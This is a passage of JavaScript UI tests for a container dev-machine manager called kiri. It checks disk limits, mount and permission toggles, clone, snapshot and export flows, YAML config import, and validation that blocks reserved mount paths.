    images: [], volumes: [], networks: [],
  });
  openMachine("stor", "overview");
  if (!document.getElementById("mbody").textContent.includes("of 20 GB")) {
    throw new Error("Overview must show disk used of 20 GB limit");
  }
  document.querySelector('[data-m="tab"][data-tab="settings"]').click();
  kiri.on({
    type: "inspect",
    id: "ms1",
    info: { Id: "ms1", Config: { Image: "ubuntu:24.04" }, HostConfig: { NanoCpus: 0, Memory: 0, StorageOpt: { size: "20G" }, RestartPolicy: { Name: "unless-stopped" } }, NetworkSettings: { Networks: {} } },
  });
  const sDiskIn = document.querySelector('[data-lim="disk"] input');
  if (!sDiskIn) throw new Error("storage-limited machine must render disk stepper in Settings");
  eq(sDiskIn.value, "20", "Settings disk initial value");
  if (!document.querySelector('[data-lim="disk"] [data-by="-1"]').disabled) {
    throw new Error("Settings disk minus button must be disabled at current floor");
  }
  sDiskIn.value = "10"; sDiskIn.dispatchEvent(new Event("input", { bubbles: true }));
  if (!document.getElementById("ms-save").disabled) throw new Error("shrinking storage below 20 GB must disable Save");
  if (!document.querySelector('[data-lim="disk"] small').textContent.includes("Can't shrink")) {
    throw new Error("shrinking storage must show Can't shrink message");
  }
  sDiskIn.value = "40"; sDiskIn.dispatchEvent(new Event("input", { bubbles: true }));
  if (document.getElementById("ms-save").disabled) throw new Error("growing storage to 40 GB must enable Save");
  document.getElementById("mset").dispatchEvent(new Event("submit", { bubbles: true, cancelable: true }));
  const storUpd = sent.findLast((x) => x.cmd === "machineupdate");
  eq(storUpd?.value?.storagemb, 40960, "machineupdate storagemb");

  // Unlimited machine shows read-only Shared disk row in Settings
  openMachine("unlim", "settings");
  kiri.on({
    type: "inspect",
    id: "ms2",
    info: { Id: "ms2", Config: { Image: "ubuntu:24.04" }, HostConfig: { NanoCpus: 0, Memory: 0, RestartPolicy: { Name: "unless-stopped" } }, NetworkSettings: { Networks: {} } },
  });
  if (document.querySelector('[data-lim="disk"]')) throw new Error("unlimited machine must not render disk stepper");
  if (!document.getElementById("mbody").textContent.includes("Shared disk")) {
    throw new Error("unlimited machine must show Shared disk in Settings");
  }
});

// 4. New machine extra mounts, opt-in Docker access, SSH agent forwarding, and multi-editor launcher
t("workflow essentials: mounts, docker, ssh-agent, and multi-editor menu", () => {
  newMachine("ubuntu");
  const dlg = document.querySelector(".dialog.nm");
  if (!dlg) throw new Error("dialog did not open");

  // Add an extra mount via #n-addmount, edit target, toggle RO, and verify CLI command preview + payload
  dlg.querySelector("#n-addmount").click();
  kiri.on({ type: "machinepicked", kind: "dir", path: "/Users/ada/src", fat: false });
  const tgtIn = dlg.querySelector('[data-mtgt="0"]');
  if (!tgtIn || tgtIn.value !== "/mnt/src") throw new Error("default mount target mismatch: " + tgtIn?.value);
  tgtIn.value = "/workspace"; tgtIn.dispatchEvent(new Event("input", { bubbles: true }));
  const roBox = dlg.querySelector('[data-mro="0"]');
  roBox.checked = true; roBox.dispatchEvent(new Event("change", { bubbles: true }));

  // Reserved mount targets (/etc, /var/run, /run/kiri-ssh), home collisions, and /tmp with systemd disable Create
  for (const badTarget of ["/etc", "/var/run", "/run/kiri-ssh", "/Users/ada", "/workspace:ro"]) {
    tgtIn.value = badTarget; tgtIn.dispatchEvent(new Event("input", { bubbles: true }));
    if (!dlg.querySelector("#n-go").disabled) throw new Error(`mount target ${badTarget} must disable Create`);
  }
  const sysSw = dlg.querySelector("#n-sys");
  sysSw.checked = true; sysSw.dispatchEvent(new Event("change", { bubbles: true }));
  tgtIn.value = "/tmp"; tgtIn.dispatchEvent(new Event("input", { bubbles: true }));
  if (!dlg.querySelector("#n-go").disabled) throw new Error("/tmp with systemd must disable Create");
  sysSw.checked = false; sysSw.dispatchEvent(new Event("change", { bubbles: true }));
  tgtIn.value = "/workspace"; tgtIn.dispatchEvent(new Event("input", { bubbles: true }));

  // Forbidden host/drive roots (//, /., C:\Users, \\?\C:\Users) disable Create on every OS
  for (const badHost of ["//", "/.", "C:\\Users", "\\\\?\\C:\\Users"]) {
    dlg.querySelector("#n-addmount").click();
    kiri.on({ type: "machinepicked", kind: "dir", path: badHost, fat: false });
    if (!dlg.querySelector("#n-go").disabled) throw new Error(`forbidden host root ${badHost} must disable Create`);
    dlg.querySelector('[data-mrm="1"]').click();
  }
  // On non-WSL Unix, a regular drive mounted at /mnt/d is allowed; under WSL, /mnt, /mnt/c, and /mnt/c/Users are blocked
  if (!WIN) {
    mach.info.wsl = false;
    dlg.querySelector("#n-addmount").click();
    kiri.on({ type: "machinepicked", kind: "dir", path: "/mnt/d", fat: false });
    if (dlg.querySelector("#n-go").disabled) throw new Error("native non-WSL /mnt/d mount must remain allowed");
    dlg.querySelector('[data-mrm="1"]').click();
  }
  mach.info.wsl = true;
  for (const badWsl of ["/mnt", "/mnt/c", "/mnt/c/Users"]) {
    dlg.querySelector("#n-addmount").click();
    kiri.on({ type: "machinepicked", kind: "dir", path: badWsl, fat: false });
    if (!dlg.querySelector("#n-go").disabled) throw new Error(`forbidden WSL root ${badWsl} must disable Create`);
    dlg.querySelector('[data-mrm="1"]').click();
  }
  mach.info.wsl = false;

  // Toggle opt-in SSH agent and Docker access
  const sshSw = dlg.querySelector("#n-sshagent");
  sshSw.checked = true; sshSw.dispatchEvent(new Event("change", { bubbles: true }));
  const docSw = dlg.querySelector("#n-docker");
  docSw.checked = true; docSw.dispatchEvent(new Event("change", { bubbles: true }));

  const cmd = dlg.querySelector("#n-cmd code").textContent;
  for (const part of ["--mount /Users/ada/src:/workspace:ro", "--docker", "--ssh-agent"]) {
    if (!cmd.includes(part)) throw new Error(`missing ${part} in ${cmd}`);
  }
  const badges = dlg.querySelector("#nm-h-badges").textContent;
  if (!badges.includes("docker") || !badges.includes("ssh-agent")) {
    throw new Error("missing docker/ssh-agent hero badges: " + badges);
  }
  dlg.querySelector("#n-go").click();
  const req = sent.findLast((x) => x.cmd === "machinecreate");
  if (!req || !req.value.docker || !req.value.sshAgent) throw new Error("docker/sshAgent flags missing in machinecreate");
  eq(req.value.mounts?.length, 1, "mounts count");
  eq(req.value.mounts[0].target, "/workspace", "mount target");
  eq(req.value.mounts[0].ro, true, "mount ro");
  mach.pending.clear();

  // Machine with docker, ssh-agent, and mounts labels renders chips, Overview rows, and detected editors menu
  kiri.on({
    type: "lists",
    containers: [
      {
        Id: "mw1",
        Names: ["/machine-work"],
        Image: "ubuntu:24.04",
        State: "running",
        Status: "Up 5m",
        Ports: [],
        Labels: {
          "dev.kiri.machine": "work",
          "dev.kiri.machine.distro": "ubuntu",
          "dev.kiri.machine.home": "local",
          "dev.kiri.machine.docker": "1",
          "dev.kiri.machine.ssh_agent": "1",
          "dev.kiri.machine.mounts": JSON.stringify([{ source: "/Users/ada/src", target: "/workspace", ro: true }]),
        },
      },
    ],
    images: [], volumes: [], networks: [],
  });
  kiri.on({ type: "machinessh", enabled: true, hasCode: true, editors: ["code", "cursor", "zed"] });
  openMachine("work", "overview");
  const headText = document.querySelector(".dhead").textContent;
  if (!headText.includes("docker") || !headText.includes("ssh-agent") || !headText.includes("1 mount")) {
    throw new Error("missing workflow chips in header: " + headText);
  }
  const ovText = document.getElementById("mbody").textContent;
  for (const s of ["/Users/ada/src", "/workspace", "/var/run/docker.sock", "host agent forwarded", "kiri machine code work"]) {
    if (!ovText.includes(s)) throw new Error(`Overview missing ${s}`);
  }
  document.querySelector('.dacts [data-m="menu"]').click();
  const cursorBtn = document.querySelector('.mmenu [data-m="editor"][data-ed="cursor"]');
  const zedBtn = document.querySelector('.mmenu [data-m="editor"][data-ed="zed"]');
  if (!cursorBtn || !zedBtn) throw new Error("detected Cursor and Zed menu items missing");
  cursorBtn.click();
  const edReq = sent.findLast((x) => x.cmd === "machinessh");
  if (!edReq || edReq.value.action !== "editor" || edReq.value.editor !== "cursor") {
    throw new Error("editor click did not send cursor action: " + JSON.stringify(edReq));
  }
});

// 5. Machine lifecycle: Clone dialog, Snapshots tab (list/create/restore/delete), and Export
t("lifecycle: clone dialog, snapshots tab, and export flow", () => {
  kiri.on({
    type: "lists",
    containers: [
      {
        Id: "ml1",
        Names: ["/machine-work"],
        Image: "ubuntu:24.04",
        State: "running",
        Status: "Up 5m",
        Ports: [],
        Labels: {
          "dev.kiri.machine": "work",
          "dev.kiri.machine.distro": "ubuntu",
          "dev.kiri.machine.home": "local",
        },
      },
    ],
    images: [], volumes: [], networks: [],
  });
  openMachine("work", "overview");
  document.querySelector('.dacts [data-m="menu"]').click();
  const menuText = document.querySelector(".mmenu")?.textContent || "";
  for (const label of ["Clone…", "Snapshots", "Export…"]) {
    if (!menuText.includes(label)) throw new Error(`machine menu missing ${label}: ${menuText}`);
  }

  // Clone dialog validates name and submits machineclone
  document.querySelector('.mmenu [data-m="clone"]').click();
  const cDlg = document.querySelector(".mclone-scrim .dialog");
  if (!cDlg) throw new Error("clone dialog did not open");
  const cName = cDlg.querySelector("#mc-name");
  eq(cName.value, "work-copy", "clone default name");
  cName.value = "work"; cName.dispatchEvent(new Event("input", { bubbles: true }));
  if (!cDlg.querySelector("#mc-go").disabled) throw new Error("duplicate clone name must disable Clone");
  cName.value = "work-exp"; cName.dispatchEvent(new Event("input", { bubbles: true }));
  if (cDlg.querySelector("#mc-go").disabled) throw new Error("valid clone name must enable Clone");
  cDlg.querySelector("#mc-home").value = "local";
  cDlg.querySelector("#mc-go").click();
  const cloneReq = sent.findLast((x) => x.cmd === "machineclone");
  eq(cloneReq?.value?.src, "work", "machineclone src");
  eq(cloneReq?.value?.name, "work-exp", "machineclone dst");
  eq(cloneReq?.value?.home, "local", "machineclone home override");
  mach.pending.clear();

  // Snapshots tab: lists snapshots, validates name, creates, confirms restore, and deletes
  openMachine("work", "snapshots");
  const listReq = sent.findLast((x) => x.cmd === "machinesnapshots");
  eq(listReq?.value?.action, "list", "opening Snapshots tab requests list");
  eq(listReq?.value?.name, "work", "list targets open machine");

  kiri.on({
    type: "machinesnapshots",
    name: "work",
    action: "list",
    snapshots: [{ name: "clean-base", created: Math.floor(Date.now() / 1000) - 120, size: 120 * 1024 * 1024, id: "sha256:abc" }],
  });
  if (!document.getElementById("mbody").textContent.includes("clean-base")) {
    throw new Error("Snapshots tab must render listed snapshots");
  }
  const newSnapBtn = document.getElementById("msnap-new");
  if (!newSnapBtn) throw new Error("Snapshots tab must render New snapshot button");
  newSnapBtn.click();
  const snapIn = document.getElementById("msnap-name");
  if (!snapIn) throw new Error("New snapshot modal must open on click");
  snapIn.value = "-bad"; snapIn.dispatchEvent(new Event("input", { bubbles: true }));
  if (!document.getElementById("msnap-create").disabled) throw new Error("invalid snapshot name must disable Create");
  snapIn.value = "before-upgrade"; snapIn.dispatchEvent(new Event("input", { bubbles: true }));
  if (document.getElementById("msnap-create").disabled) throw new Error("valid snapshot name must enable Create");
  document.getElementById("msnap-form").dispatchEvent(new Event("submit", { bubbles: true, cancelable: true }));
  if (document.querySelector(".msnap-scrim")) throw new Error("New snapshot modal must close after submit");
  const snapCreateReq = sent.findLast((x) => x.cmd === "machinesnapshots");
  eq(snapCreateReq?.value?.action, "create", "snapshot create action");
  eq(snapCreateReq?.value?.snap, "before-upgrade", "snapshot create name");

  // Clear busy state and test Restore confirmation
  kiri.on({
    type: "machinesnapshots",
    name: "work",
    action: "create",
    snap: "before-upgrade",
    snapshots: [
      { name: "before-upgrade", created: Math.floor(Date.now() / 1000), size: 125 * 1024 * 1024, id: "sha256:def" },
      { name: "clean-base", created: Math.floor(Date.now() / 1000) - 120, size: 120 * 1024 * 1024, id: "sha256:abc" },
    ],
  });
  document.querySelector('[data-m="snaprestore"][data-snap="clean-base"]').click();
  const confirmBtn = document.querySelector(".scrim .dialog .btn.primary, .scrim .dialog .btn.danger");
  if (!confirmBtn) throw new Error("restore confirmation dialog did not open");
  confirmBtn.click();
  const snapRestoreReq = sent.findLast((x) => x.cmd === "machinesnapshots");
  eq(snapRestoreReq?.value?.action, "restore", "snapshot restore action");
  eq(snapRestoreReq?.value?.snap, "clean-base", "snapshot restore name");

  // Intermediate daemon lists refresh during restore (old container renamed to machine-rb-*)
  // must hide the rollback container and keep the open detail panel pinned on "work".
  kiri.on({
    type: "lists",
    containers: [
      {
        Id: "ml1",
        Names: ["/machine-rb-1a2b"],
        Image: "ubuntu:24.04",
        State: "exited",
        Status: "Exited (0)",
        Ports: [],
        Labels: { "dev.kiri.machine": "rb-1a2b", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local" },
      },
    ],
    images: [], volumes: [], networks: [],
  });
  eq(mach.open, "work", "detail view stays open on work during restore rename");
  if (mAll().some((x) => x.name === "rb-1a2b")) {
    throw new Error("temporary rollback container must stay hidden during restore");
  }

  // Second intermediate lists refresh when the replacement container starts before
  // restore completes (plus a stray list reply) must keep controls disabled and busy set.
  kiri.on({
    type: "lists",
    containers: [
      {
        Id: "ml1",
        Names: ["/machine-rb-1a2b"],
        Image: "ubuntu:24.04",
        State: "exited",
        Status: "Exited (0)",
        Ports: [],
        Labels: { "dev.kiri.machine": "rb-1a2b", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local" },
      },
      {
        Id: "ml2",
        Names: ["/machine-work"],
        Image: "kiri-machine-base/work:restore-1",
        State: "running",
        Status: "Up 1s",
        Ports: [],
        Labels: { "dev.kiri.machine": "work", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local" },
      },
    ],
    images: [], volumes: [], networks: [],
  });
  kiri.on({
    type: "machinesnapshots",
    name: "work",
    action: "list",
    snapshots: [
      { name: "before-upgrade", created: Math.floor(Date.now() / 1000), size: 125 * 1024 * 1024, id: "sha256:def" },
      { name: "clean-base", created: Math.floor(Date.now() / 1000) - 120, size: 120 * 1024 * 1024, id: "sha256:abc" },
    ],
  });
  if (!document.querySelector('[data-m="snaprestore"][data-snap="clean-base"]').disabled) {
    throw new Error("stray list reply mid-restore must not re-enable Restore button");
  }
  if (!mFind("work")?.busy) {
    throw new Error("replacement container must stay marked busy until restore finishes");
  }
  if (document.querySelector('.dacts [data-m="delete"]')) {
    throw new Error("Delete button must be hidden while restore is in progress");
  }
  openMachine("work", "settings");
  if (document.getElementById("mset")) {
    throw new Error("Settings form must be blocked while restore is in progress");
  }
  openMachine("work", "snapshots");

  // Restore finishes (emits newId before refreshed lists arrive with ml3) and keeps controls locked until lists delivers ml3
  kiri.on({
    type: "machinesnapshots",
    name: "work",
    action: "restore",
    snap: "clean-base",
    newId: "ml3",
    snapshots: [
      { name: "before-upgrade", created: Math.floor(Date.now() / 1000), size: 125 * 1024 * 1024, id: "sha256:def" },
      { name: "clean-base", created: Math.floor(Date.now() / 1000) - 120, size: 120 * 1024 * 1024, id: "sha256:abc" },
    ],
  });
  if (!mach.restoring.has("work")) {
    throw new Error("restoring lock must remain until lists delivers newId");
  }
  if (document.querySelector('.dacts [data-m="delete"]')) {
    throw new Error("Delete button must stay hidden when restore reply precedes refreshed lists");
  }
  // Switching tabs before lists arrives must not leave mach.openId stuck on the old ID once lists delivers ml3
  openMachine("work", "overview");
  openMachine("work", "snapshots");
  kiri.on({
    type: "lists",
    containers: [
      {
        Id: "ml3",
        Names: ["/machine-work"],
        Image: "kiri-machine-base/work:restore-1",
        State: "running",
        Status: "Up 1s",
        Ports: [],
        Labels: { "dev.kiri.machine": "work", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local" },
      },
      {
        Id: "ml9",
        Names: ["/machine-other"],
        Image: "ubuntu:24.04",
        State: "running",
        Status: "Up 5m",
        Ports: [],
        Labels: { "dev.kiri.machine": "other", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local" },
      },
    ],
    images: [], volumes: [], networks: [],
  });
  if (mach.restoring.has("work")) {
    throw new Error("restoring lock must clear once lists delivers newId");
  }
  if (!document.querySelector('.dacts [data-m="delete"]')) {
    throw new Error("Delete button must re-enable after lists delivers restored machine");
  }
  eq(mach.open, "work", "detail view remains open on work after restore");
  eq(mach.openId, "ml3", "detail view tracks new container ID after restore even after tab switch");

  // Unsaved Settings edits on another machine must survive delayed snapshot replies, restores, and lists clearing restoring
  openMachine("other", "settings");
  kiri.on({
    type: "inspect",
    id: "ml9",
    info: {
      Id: "ml9",
      Name: "/machine-other",
      Config: { Labels: { "dev.kiri.machine": "other", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local" } },
      HostConfig: {},
      State: { Running: true },
    },
  });
  const otherNameInput = document.getElementById("ms-name");
  if (!otherNameInput) throw new Error("other Settings form did not render");
  otherNameInput.value = "other-edited";
  otherNameInput.dispatchEvent(new Event("input", { bubbles: true }));
  // Simulate work finishing a background restore via lists while other has unsaved Settings edits
  mach.restoring.set("work", { oldId: "ml3", newId: "ml4", snap: "clean-base", placeholder: null });
  kiri.on({
    type: "lists",
    containers: [
      {
        Id: "ml4",
        Names: ["/machine-work"],
        Image: "kiri-machine-base/work:restore-2",
        State: "running",
        Status: "Up 1s",
        Ports: [],
        Labels: { "dev.kiri.machine": "work", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local" },
      },
      {
        Id: "ml9",
        Names: ["/machine-other"],
        Image: "ubuntu:24.04",
        State: "running",
        Status: "Up 5m",
        Ports: [],
        Labels: { "dev.kiri.machine": "other", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local" },
      },
    ],
    images: [], volumes: [], networks: [],
  });
  if (mach.restoring.has("work")) throw new Error("lists delivering ml4 must clear work restoring lock");
  eq(document.getElementById("ms-name")?.value, "other-edited", "lists clearing unrelated restore must preserve unsaved Settings edits");
  kiri.on({
    type: "machinesnapshots",
    name: "work",
    action: "restore",
    snap: "clean-base",
    newId: "ml4",
    snapshots: [
      { name: "before-upgrade", created: Math.floor(Date.now() / 1000), size: 125 * 1024 * 1024, id: "sha256:def" },
      { name: "clean-base", created: Math.floor(Date.now() / 1000) - 120, size: 120 * 1024 * 1024, id: "sha256:abc" },
    ],
  });
  kiri.on({ type: "machinesnapshots", name: "other", action: "list", snapshots: [] });
  eq(document.getElementById("ms-name")?.value, "other-edited", "restore/list replies must preserve unsaved Settings edits");

  // Open New snapshot modal stays intact across background snapshot list refreshes.
  mach.snapshots.delete("other");
  openMachine("other", "snapshots");
  document.getElementById("msnap-new").click();
  const draftInp = document.getElementById("msnap-name");
  if (!draftInp) throw new Error("other New snapshot modal input did not render");
  draftInp.focus();
  draftInp.value = "my-draft-snap";
  draftInp.setSelectionRange(3, 8);
  draftInp.dispatchEvent(new Event("input", { bubbles: true }));
  kiri.on({
    type: "machinesnapshots",
    name: "other",
    action: "list",
    snapshots: [{ name: "snap-1", created: Math.floor(Date.now() / 1000), size: 10 * 1024 * 1024, id: "sha256:111" }],
  });
  const afterLoadInp = document.getElementById("msnap-name");
  eq(afterLoadInp?.value, "my-draft-snap", "typed snapshot name in modal must survive initial list load");
  eq(document.activeElement, afterLoadInp, "snapshot modal input must keep focus across list load");
  eq(afterLoadInp?.selectionStart, 3, "snapshot modal input must keep selectionStart across list load");
  eq(afterLoadInp?.selectionEnd, 8, "snapshot modal input must keep selectionEnd across list load");
  if (document.getElementById("msnap-create")?.disabled) throw new Error("Create snapshot button must stay enabled for valid modal draft");
  document.querySelector(".msnap-scrim [data-x]")?.click();
  openMachine("work", "snapshots");
  document.querySelector('[data-m="snapdelete"][data-snap="before-upgrade"]').click();
  const delBtn = document.querySelector(".scrim .dialog .btn.danger");
  if (!delBtn) throw new Error("snapshot delete confirmation dialog did not open");
  delBtn.click();
  const snapDelReq = sent.findLast((x) => x.cmd === "machinesnapshots");
  eq(snapDelReq?.value?.action, "delete", "snapshot delete action");
  eq(snapDelReq?.value?.snap, "before-upgrade", "snapshot delete name");

  // Export triggers native save picker then machineexport
  document.querySelector('.dacts [data-m="menu"]').click();
  document.querySelector('.mmenu [data-m="export"]').click();
  const pickSaveReq = sent.findLast((x) => x.cmd === "machinepicksave");
  eq(pickSaveReq?.value?.defaultName, "work.tar.gz", "export save dialog defaultName");
  kiri.on({ type: "machinepicked", kind: "save", path: "/tmp/work.tar.gz" });
  const exportReq = sent.findLast((x) => x.cmd === "machineexport");
  eq(exportReq?.value?.name, "work", "machineexport name");
  eq(exportReq?.value?.path, "/tmp/work.tar.gz", "machineexport path");
  kiri.on({ type: "machineexported", name: "work", path: "/tmp/work.tar.gz", size: 42 * 1024 * 1024 });
  if (mach.exporting.has("work")) throw new Error("machineexported must clear mach.exporting");
});

t("declarative config import and post-create Settings mounts and toggles", () => {
  kiri.on({
    type: "machineinfo",
    user: "ada",
    uid: 501,
    hostHome: "/Users/ada",
    ownHome: "/home/ada",
    hostDir: "/Users",
    cpus: 8,
    memMb: 8192,
    diskMb: 64 * 1024,
    arch: "aarch64",
    wsl: false,
  });
  kiri.on({
    type: "lists",
    containers: [
      {
        Id: "mc1",
        Names: ["/machine-dev"],
        Image: "ubuntu:24.04",
        State: "running",
        Status: "Up 2m",
        Ports: [],
        Labels: {
          "dev.kiri.machine": "dev",
          "dev.kiri.machine.distro": "ubuntu",
          "dev.kiri.machine.home": "local",
          "dev.kiri.machine.mounts": JSON.stringify([{ source: "/tmp/existing", target: "/existing", ro: true }]),
        },
      },
      {
        Id: "mc2",
        Names: ["/machine-alp"],
        Image: "alpine:3.22",
        State: "running",
        Status: "Up 1m",
        Ports: [],
        Labels: {
          "dev.kiri.machine": "alp",
          "dev.kiri.machine.distro": "alpine",
          "dev.kiri.machine.home": "local",
        },
      },
    ],
    images: [], volumes: [], networks: [],
  });
  show("machines");

  // 1. Create dialog: Import config (.yaml) pre-fills form, maps debian:12 -> debian:bookworm,
  // preserves auto_start/autoports, omits redundant config mounts in CLI preview, and forwards provision on create + retry.
  newMachine("ubuntu");
  document.getElementById("n-importcfg").click();
  eq(sent.at(-1)?.cmd, "machinepickconfig", "Import config button triggers native picker");
  kiri.on({
    type: "machineconfigloaded",
    path: "/tmp/dev.yaml",
    fileName: "dev.yaml",
    config: {
      distro: "debian:12",
      home: "local",
      cpus: 2,
      memory_mb: 2048,
      auto_start: false,
      autoports: false,
      systemd: true,
      docker: true,
      ssh_agent: true,
      host_bridge: true,
      mounts: [{ source: "/tmp/repo", target: "/workspace", ro: false }],
      provision: { packages: ["git", "curl"], write_files: [], ssh_authorized_keys: ["ssh-ed25519 AAAA ada@mac"], runcmd: ["echo ok"] },
    },
  });
  if (document.getElementById("r-cfg").hidden) throw new Error("config file row must appear after import");
  if (!document.getElementById("s-cfg").textContent.includes("2 pkg")) throw new Error("config summary missing packages count");
  if (!document.getElementById("n-docker").checked || !document.getElementById("n-sshagent").checked || !document.getElementById("n-bridge").checked || !document.getElementById("n-sys").checked) {
    throw new Error("imported toggles must populate Create dialog");
  }
  const previewCmd = document.querySelector("#n-cmd code").textContent;
  if (!previewCmd.includes("--config /tmp/dev.yaml")) {
    throw new Error("CLI command preview must show --config path");
  }
  if (!previewCmd.includes("--host-bridge")) {
    throw new Error(`CLI command preview must include --host-bridge when enabled: ${previewCmd}`);
  }
  if (previewCmd.includes("--mount /tmp/repo:/workspace")) {
    throw new Error(`CLI preview must not duplicate mounts already in --config: ${previewCmd}`);
  }
  // Switching to host home with ssh_authorized_keys must block Create until home: local is selected.
  if (!WIN) {
    document.getElementById("n-home").value = "host";
    document.getElementById("n-home").dispatchEvent(new Event("change", { bubbles: true }));
    if (!document.getElementById("n-go").disabled) throw new Error("ssh_authorized_keys with host home must disable Create");
    document.getElementById("n-home").value = "local";
    document.getElementById("n-home").dispatchEvent(new Event("change", { bubbles: true }));
    if (document.getElementById("n-go").disabled) throw new Error("Create must re-enable once home: local is chosen");
  }
  document.getElementById("n-name").value = "cfg-box";
  document.getElementById("n-name").dispatchEvent(new Event("input", { bubbles: true }));
  document.getElementById("n-go").click();
  const createReq = sent.findLast((x) => x.cmd === "machinecreate");
  eq(createReq?.value?.name, "cfg-box", "machinecreate name from imported config");
  eq(createReq?.value?.image, "debian:bookworm", "debian:12 must map to debian:bookworm, not default trixie");
  eq(createReq?.value?.auto, false, "machinecreate must preserve auto_start: false");
  eq(createReq?.value?.autoports, false, "machinecreate must preserve autoports: false");
  eq(createReq?.value?.hostBridge, true, "machinecreate must pass hostBridge from imported config");
  eq(createReq?.value?.provision?.packages?.length, 2, "machinecreate passes provision packages");

  // Retry after a provisioning failure must forward provision payload to machinesetup.
  kiri.on({
    type: "lists",
    containers: [
      ...ui.containers,
      {
        Id: "mc-cfg",
        Names: ["/machine-cfg-box"],
        Image: "debian:bookworm",
        State: "running",
        Status: "Up 1s",
        Ports: [],
        Labels: { "dev.kiri.machine": "cfg-box", "dev.kiri.machine.distro": "debian", "dev.kiri.machine.home": "local" },
      },
    ],
    images: [], volumes: [], networks: [],
  });
  kiri.on({ type: "machinefail", name: "cfg-box", status: "Provisioning failed", what: "cfg-box started, but provisioning failed", why: "apt failed", kind: "setup" });
  openMachine("cfg-box", "overview");
  document.querySelector('[data-m="retry"][data-n="cfg-box"]')?.click();
  const retryReq = sent.findLast((x) => x.cmd === "machinesetup");
  eq(retryReq?.value?.name, "cfg-box", "retry sends machinesetup for cfg-box");
  eq(retryReq?.value?.provision?.packages?.length, 2, "retry must forward provision spec");

  // Unlisted distro tag (e.g. ubuntu:20.04) falls back to custom image so tag is never dropped.
  // Also test re-importing a second config resets stale toggles/folder/mount DOM cache,
  // arch: linux/amd64 and storage == have.disk are preserved, and disabling imported permissions omits --config from CLI preview.
  newMachine("ubuntu");
  document.getElementById("n-importcfg").click();
  kiri.on({
    type: "machineconfigloaded",
    path: "/tmp/first.yaml",
    fileName: "first.yaml",
    config: {
      distro: "ubuntu:20.04",
      home: "/tmp/custom-home",
      folder: "/Volumes/Work",
      docker: true,
      ssh_agent: true,
      systemd: true,
      mounts: [{ source: "/tmp/shared", target: "/one", ro: true }],
    },
  });
  eq(document.getElementById("n-img").value, "ubuntu:20.04", "unlisted distro tag must fall back to custom image");
  if (document.getElementById("r-extra").hidden) throw new Error("extra folder must remain visible when home is a custom folder");
  eq(document.querySelector('[data-mtgt="0"]')?.value, "/one", "first import mount target");
  if (!document.querySelector('[data-mro="0"]')?.checked) throw new Error("first import mount RO must be checked");

  // Picking a different custom home must preserve the independent extra folder and override --home cleanly.
  document.getElementById("n-ch").click();
  kiri.on({ type: "machinepicked", kind: "dir", path: "/tmp/custom-home-2", fat: false });
  if (document.getElementById("r-extra").hidden) throw new Error("changing custom home must not wipe independent extra folder");
  if (!document.querySelector("#n-cmd code").textContent.includes("--home /tmp/custom-home-2")) {
    throw new Error("CLI preview must reflect changed custom home");
  }

  // Disabling an imported permission or removing an imported mount must omit --config from CLI preview.
  document.getElementById("n-docker").checked = false;
  document.getElementById("n-docker").dispatchEvent(new Event("change", { bubbles: true }));
  const modifiedCmd = document.querySelector("#n-cmd code").textContent;
  if (modifiedCmd.includes("--config ")) {
    throw new Error(`CLI preview must omit --config after disabling imported docker permission: ${modifiedCmd}`);
  }
  if (modifiedCmd.includes("--docker")) {
    throw new Error(`CLI preview must not re-enable disabled docker: ${modifiedCmd}`);
  }

  // Re-importing a second config must reset stale toggles/folder AND refresh mount target/RO DOM for same source path.
  // Importing cpus/memory >= host capacity must retain --config unchanged.
  document.getElementById("n-importcfg").click();
  kiri.on({
    type: "machineconfigloaded",
    path: "/tmp/second.yaml",
    fileName: "second.yaml",
    config: {
      distro: "ubuntu:24.04",
      home: "local",
      cpus: 16,
      memory_mb: 16384,
      arch: "linux/amd64",
      storage_mb: 64 * 1024,
      mounts: [{ source: "/tmp/shared", target: "/two", ro: false }],
      provision: { packages: ["jq"], write_files: [], ssh_authorized_keys: [], runcmd: [] },
    },
  });
  if (!document.querySelector("#n-cmd code").textContent.includes("--config /tmp/second.yaml")) {
    throw new Error("unchanged import with cpus/memory >= host capacity must retain --config");
  }
  if (document.getElementById("n-docker").checked || document.getElementById("n-sshagent").checked || document.getElementById("n-sys").checked) {
    throw new Error("re-importing a second config must clear stale toggles from first config");
  }
  if (!document.getElementById("r-extra").hidden) throw new Error("re-importing a second config must clear stale folder");
  eq(document.querySelector('[data-mtgt="0"]')?.value, "/two", "re-import must refresh mount target DOM even for identical source");
  if (document.querySelector('[data-mro="0"]')?.checked) throw new Error("re-import must refresh mount RO checkbox DOM");
  // Switching from imported home: local back to own home (host on Unix) emits explicit --home host while keeping --config.
  if (!WIN) {
    document.getElementById("n-home").value = "host";
    document.getElementById("n-home").dispatchEvent(new Event("change", { bubbles: true }));
    const hostHomeCmd = document.querySelector("#n-cmd code").textContent;
    if (!hostHomeCmd.includes("--config /tmp/second.yaml") || !hostHomeCmd.includes("--home host")) {
      throw new Error(`switching to own home must emit explicit --home host while keeping --config: ${hostHomeCmd}`);
    }
    document.getElementById("n-home").value = "local";
    document.getElementById("n-home").dispatchEvent(new Event("change", { bubbles: true }));
  }
  document.getElementById("n-name").value = "cfg-box-2";
  document.getElementById("n-name").dispatchEvent(new Event("input", { bubbles: true }));
  document.getElementById("n-go").click();
  const createReq2 = sent.findLast((x) => x.cmd === "machinecreate");
  eq(createReq2?.value?.intel, true, "arch: linux/amd64 must set intel=true");
  eq(createReq2?.value?.storagemb, 64 * 1024, "storage_mb equal to host disk must remain pinned, not dropped to null");

  // Clearing the disk input and blurring must preserve storagePinned (invalid entry restores pinned value).
  newMachine("ubuntu");
  document.getElementById("n-importcfg").click();
  kiri.on({
    type: "machineconfigloaded",
    path: "/tmp/pinned.yaml",
    fileName: "pinned.yaml",
    config: { distro: "ubuntu:24.04", home: "local", storage_mb: 64 * 1024 },
  });
  const diskInp = document.querySelector('[data-k="disk"] input');
  diskInp.value = "";
  diskInp.dispatchEvent(new Event("input", { bubbles: true }));
  diskInp.dispatchEvent(new Event("blur", { bubbles: true }));
